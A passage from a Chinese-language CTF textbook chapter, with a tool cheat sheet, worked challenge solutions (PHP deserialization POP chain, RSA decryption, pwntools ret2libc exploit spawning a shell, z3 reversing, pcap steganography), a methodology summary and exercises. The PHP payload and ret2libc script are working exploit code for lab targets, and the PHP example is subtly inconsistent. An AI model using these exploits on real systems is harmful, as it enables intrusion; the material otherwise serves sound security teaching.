checksec --file=./vuln
# RELRO: Full/Partial/No
# Stack: Canary found / No canary found
# NX: NX enabled/disabled
# PIE: PIE enabled/disabled

# 5. radare2 - 开源逆向工具
r2 -A ./binary               # 打开并分析
afl                          # 列出函数
s main                       # 跳转到main
pdf                          # 反汇编函数
V                            # 可视化模式

# 6. Ghidra - 开源反编译工具
# 提供与IDA类似的反编译功能
# 完全免费，支持多种架构

# 7. Cutter - 基于rizin的GUI工具
# 图形化界面，易于使用
# 集成了反汇编、反编译、调试功能

# 8. Seccomp-tools - 分析seccomp沙箱规则
seccomp-tools dump ./binary

# 9. gdb-multiarch - 多架构调试
gdb-multiarch ./arm_binary
set architecture arm
```

---

## 15.8 历届真题精讲——经典CTF题目解题思路拆解

本节通过分析几道经典CTF真题，展示完整的解题思路和方法论。

### 15.8.1 Web题：[CISCN 2019] 总决赛 Day2 Web1

**题目描述：** 一个PHP反序列化题目，需要通过POP链构造获取flag。

```php
<?php
// 题目源码分析
class A {
    public $var1;
    public function __toString() {
        return $this->var1->show();
    }
}

class B {
    public $var2;
    public function show() {
        echo $this->var2;
    }
}

class C {
    public $var3;
    public function __destruct() {
        echo $this->var3;
    }
}

// 输入点：反序列化用户可控的cookie
$obj = unserialize($_GET['data']);
?>
```

**解题思路：**

```python
# 1. 分析魔术方法链
# C.__destruct -> echo $this->var3
# 如果var3是A对象，会触发A.__toString
# A.__toString -> $this->var1->show()
# 如果var1是B对象，会调用B.show
# B.show -> echo $this->var2
# 我们可以让var2是任意内容

# 2. 构造POP链实现文件读取
# 需要找到能够读取flag的链路
# 利用php://filter读取文件

# 3. 构造payload
import requests
import pickle
import urllib

class C:
    def __init__(self):
        self.var3 = None

class A:
    def __init__(self):
        self.var1 = None

class B:
    def __init__(self):
        self.var2 = None

# 构造链: C -> A -> B
b = B()
b.var2 = "php://filter/convert.base64-encode/resource=/flag"

a = A()
a.var1 = b

c = C()
c.var3 = a

# PHP序列化
payload = 'O:1:"C":1:{s:4:"var3";O:1:"A":1:{s:4:"var1";O:1:"B":1:{s:4:"var2";s:52:"php://filter/convert.base64-encode/resource=/flag";}}}'

r = requests.get(f'http://target/?data={urllib.parse.quote(payload)}')
print(r.text)
```

### 15.8.2 Crypto题：[Google CTF 2019] RSA

**题目描述：** 给定RSA的n、e、c，其中n可以被分解。

```python
from Crypto.Util.number import *
import gmpy2

# 题目给出的参数
n = 0xc0d7c72411a74da42a55f762b60dc8a728e8bf21a0f1b50b28e73b7b16ec2e2b...
e = 0x10001
c = 0x5e2b5e22b0a94f2d3e54c5c3e54a2f8f2e3c5e7c8a1b4c6e8a2d5f7b9c3e1d5...

# 步骤1：使用yafu分解n
# yafu 是一个高效的整数分解工具
# yafu "factor(n_value)"

# 步骤2：使用分解结果解密
p = 0xc0d7c72411a74da42a55f762b60dc8a7...  # 分解得到
q = n // p

assert p * q == n

phi = (p - 1) * (q - 1)
d = gmpy2.invert(e, phi)

m = pow(c, int(d), n)
flag = long_to_bytes(m)
print(f"Flag: {flag}")
```

### 15.8.3 Pwn题：栈溢出+ret2libc

**题目描述：** 一个关闭了PIE但没有canary的64位程序。

```python
#!/usr/bin/env python3
from pwn import *

# 分析二进制
elf = ELF('./pwn_challenge')
libc = ELF('./libc.so.6')

context.arch = 'amd64'
context.log_level = 'info'

def exploit():
    p = remote('challenge.ctf.com', 10001) if args.REMOTE else process('./pwn_challenge')
    
    # 步骤1：通过cyclic确定偏移
    # 发送cyclic(200)，观察崩溃时RIP的值
    # cyclic_find(0x6161616c) -> 72
    
    offset = 72
    
    # 步骤2：泄露libc地址
    # 利用puts打印puts@GOT
    pop_rdi = 0x401233  # pop rdi; ret
    ret = 0x401016      # ret (栈对齐)
    puts_plt = elf.plt['puts']
    puts_got = elf.got['puts']
    main_addr = elf.symbols['main']
    
    payload1 = b'A' * offset
    payload1 += p64(pop_rdi)
    payload1 += p64(puts_got)
    payload1 += p64(puts_plt)
    payload1 += p64(main_addr)
    
    p.sendlineafter(b'>> ', payload1)
    
    # 接收泄露的地址
    puts_addr = u64(p.recvuntil(b'\n')[:-1].ljust(8, b'\x00'))
    log.info(f"puts@libc: {hex(puts_addr)}")
    
    # 步骤3：计算libc基地址
    libc_base = puts_addr - libc.symbols['puts']
    system_addr = libc_base + libc.symbols['system']
    bin_sh_addr = libc_base + next(libc.search(b'/bin/sh'))
    
    log.info(f"libc base: {hex(libc_base)}")
    log.info(f"system: {hex(system_addr)}")
    log.info(f"/bin/sh: {hex(bin_sh_addr)}")
    
    # 步骤4：执行system("/bin/sh")
    payload2 = b'A' * offset
    payload2 += p64(ret)  # 栈对齐
    payload2 += p64(pop_rdi)
    payload2 += p64(bin_sh_addr)
    payload2 += p64(system_addr)
    
    p.sendlineafter(b'>> ', payload2)
    
    p.interactive()

if __name__ == '__main__':
    exploit()
```

### 15.8.4 Reverse题：[看雪CTF] 算法逆向

**题目描述：** 一个自定义加密算法，需要逆向还原算法并解密。

```python
# 步骤1：IDA分析得到的伪代码
# 经过逆向分析，加密算法如下：
def encrypt(plaintext, key):
    """从IDA逆向还原的加密算法"""
    result = []
    key_len = len(key)
    for i in range(len(plaintext)):
        # 第一步：异或key
        c = plaintext[i] ^ key[i % key_len]
        # 第二步：循环左移3位
        c = ((c << 3) | (c >> 5)) & 0xFF
        # 第三步：加上位置偏移
        c = (c + i) & 0xFF
        result.append(c)
    return bytes(result)

# 步骤2：逆向解密
def decrypt(ciphertext, key):
    """逆向算法进行解密"""
    result = []
    key_len = len(key)
    for i in range(len(ciphertext)):
        c = ciphertext[i]
        # 逆第三步：减去位置偏移
        c = (c - i) & 0xFF
        # 逆第二步：循环右移3位
        c = ((c >> 3) | (c << 5)) & 0xFF
        # 逆第一步：异或key
        c = c ^ key[i % key_len]
        result.append(c)
    return bytes(result)

# 步骤3：使用Z3求解（当算法复杂时）
from z3 import *

def solve_with_z3():
    s = Solver()
    
    # 目标密文（从二进制中提取）
    target = bytes.fromhex("5e2b5e22b0a94f2d3e54c5c3e54a2f8f...")
    
    # 声明flag
    flag = [BitVec(f'f{i}', 8) for i in range(len(target))]
    
    # flag格式约束
    s.add(flag[0] == ord('f'))
    s.add(flag[1] == ord('l'))
    s.add(flag[2] == ord('a'))
    s.add(flag[3] == ord('g'))
    s.add(flag[4] == ord('{'))
    
    # 加密算法约束
    key = b'SECRETKEY'
    for i in range(len(target)):
        c = flag[i] ^ key[i % len(key)]
        c = ((c << 3) | (LShR(c, 5))) & 0xFF
        c = (c + i) & 0xFF
        s.add(c == target[i])
    
    if s.check() == sat:
        m = s.model()
        result = ''.join(chr(m[flag[i]].as_long()) for i in range(len(target)))
        print(f"Flag: {result}")

# 或者直接使用还原的算法
key = b'SECRETKEY'
ciphertext = bytes.fromhex("5e2b5e22b0a94f2d3e54c5c3e54a2f8f...")
flag = decrypt(ciphertext, key)
print(f"Flag: {flag}")
```

### 15.8.5 Misc题：隐写+流量分析综合

**题目描述：** 给定一个pcap文件，其中包含HTTP流量，需要提取并分析隐藏信息。

```bash
# 步骤1：Wireshark分析流量
# 打开pcap文件，观察HTTP请求
# 发现有一个POST请求上传了图片文件

# 步骤2：导出HTTP对象
tshark -r challenge.pcap --export-objects http,exported/

# 步骤3：分析导出的图片
file exported/image.png
# 确认是PNG文件

# 步骤4：检查图片隐写
zsteg exported/image.png
# 发现LSB隐写信息

# 或者使用binwalk分离
binwalk -e exported/image.png
# 发现嵌入的压缩文件

# 步骤5：提取隐藏信息
# 如果是LSB隐写
python lsb_extract.py exported/image.png > hidden.txt

# 如果嵌入了文件
unzip exported/_image.png.extracted/flag.zip

# 步骤6：查看最终flag
cat flag.txt
# flag{traffic_analysis_and_steganography_combined}
```

### 15.8.6 解题方法论总结

```
CTF解题通用方法论：

1. 信息收集
   ├── 阅读题目描述
   ├── 查看附件/源码
   ├── 分析提示信息
   └── 搜索类似题目

2. 快速识别
   ├── 判断题目类型（Web/Crypto/Pwn/Reverse/Misc）
   ├── 识别考点和难度
   └── 选择合适的工具

3. 深入分析
   ├── Web: 手动测试 + 自动化扫描
   ├── Crypto: 算法识别 + 数学分析
   ├── Pwn: 逆向分析 + 漏洞定位
   ├── Reverse: 静态分析 + 动态调试
   └── Misc: 文件分析 + 数据提取

4. 编写Exploit
   ├── 快速原型验证
   ├── 处理边界情况
   └── 自动化测试

5. 提交Flag
   ├── 验证flag格式
   ├── 检查大小写
   └── 提交并确认

注意事项：
- 不要在一个题目上卡太久，合理分配时间
- 善用工具和脚本，提高效率
- 多看Writeup，学习不同的解题思路
- 保持好奇心，勇于尝试
- 团队协作，发挥各自优势
```

---

## 本章小结

本章系统介绍了CTF竞赛的完整知识体系：

1. **赛事体系**：了解了CTF竞赛的历史、赛制分类、国内外重点赛事和学习路径。

2. **Web安全**：深入讲解了SQL注入、XSS、SSRF、反序列化等Web题型的解题技巧和绕过方法。

3. **密码学**：覆盖了古典密码、RSA攻击、AES模式利用等密码学核心考点。

4. **二进制安全**：介绍了栈溢出、格式化字符串、堆利用等Pwn方向的基础知识。

5. **逆向工程**：讲解了汇编基础、IDA Pro使用、常见逆向题型和技巧。

6. **杂项分析**：涵盖了隐写术、流量分析、编码解码等Misc方向的技术。

7. **工具链**：介绍了pwntools、z3、CyberChef、gdb/pwndbg等竞赛核心工具。

8. **真题精讲**：通过经典题目展示了完整的解题思路和方法论。

CTF不仅是一种竞赛，更是一种高效的学习方式。通过不断练习CTF题目，可以快速提升安全技能，深入理解各种漏洞原理，并培养解决实际安全问题的能力。建议读者从入门级平台开始，逐步挑战更高难度的题目，在实战中持续成长。

---

## 练习题

### 基础题

1. **凯撒密码破解**：解密以下密文（位移量未知）：`FDUVDU`

2. **SQL注入**：在`?id=1' AND 1=1-- `成功注入的情况下，如何判断表名？

3. **格式化字符串**：`printf`的`%n`参数的作用是什么？为什么它在安全利用中很重要？

### 实践题

4. **搭建CTF环境**：使用Docker部署CTFd平台，创建一个简单的SQL注入题目。

5. **编写Exploit**：对BUUCTF上的`[HarekazeCTF2019]encode_and_encode`题目编写完整解题脚本。

6. **逆向分析**：使用IDA Pro分析一个简单的CrackMe程序，找到正确的注册码。

### 进阶题

7. **RSA攻击**：实现Wiener攻击算法，对给定的RSA参数进行攻击。

8. **堆利用**：分析glibc 2.31版本的tcache机制，编写一个Double Free漏洞的利用脚本。

9. **综合题**：参加一次在线CTF比赛（如BUUCTF月赛），至少完成2道题目并撰写Writeup。

---

> **推荐阅读**
> - 《CTF竞赛权威指南（Pwn篇）》——FlappyPig战队
> - 《从0到1：CTFer成长之路》——Nu1L战队
> - 《加密与解密》——看雪学院
> - CTF Wiki: https://ctf-wiki.org/
> - How2Heap: https://github.com/shellphish/how2heap
